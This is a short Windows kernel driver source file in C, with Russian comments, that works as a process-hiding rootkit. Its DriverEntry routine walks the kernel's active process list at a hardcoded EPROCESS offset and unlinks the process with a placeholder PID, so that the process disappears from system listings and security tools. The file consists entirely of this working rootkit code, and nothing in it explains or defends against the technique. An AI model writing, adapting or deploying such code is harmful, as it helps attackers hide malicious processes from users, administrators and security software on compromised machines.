#include <ntddk.h>

#define ACTIVE_PROCESS_LINKS_OFFSET 0x448 
ULONG g_HidePid = 0;

VOID UnloadDriver(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    DriverObject->DriverUnload = UnloadDriver;

    // Скрываем процесс
    if (g_HidePid == 0) g_HidePid = 4321; // Сюда потом подставим реальный PID

    PEPROCESS current_proc = PsGetCurrentProcess();
    PLIST_ENTRY list_entry = (PLIST_ENTRY)((ULONG_PTR)current_proc + ACTIVE_PROCESS_LINKS_OFFSET);
    PLIST_ENTRY next_entry = list_entry->Flink;

    while (next_entry != list_entry) {
        PEPROCESS target_proc = (PEPROCESS)((ULONG_PTR)next_entry - ACTIVE_PROCESS_LINKS_OFFSET);
        ULONG current_pid = (ULONG)(ULONG_PTR)PsGetProcessId(target_proc);

        if (current_pid == g_HidePid) {
            PLIST_ENTRY blink = next_entry->Blink;
            PLIST_ENTRY flink = next_entry->Flink;
            blink->Flink = flink;
            flink->Blink = blink;
            break;
        }
        next_entry = next_entry->Flink;
    }
    return STATUS_SUCCESS;
}
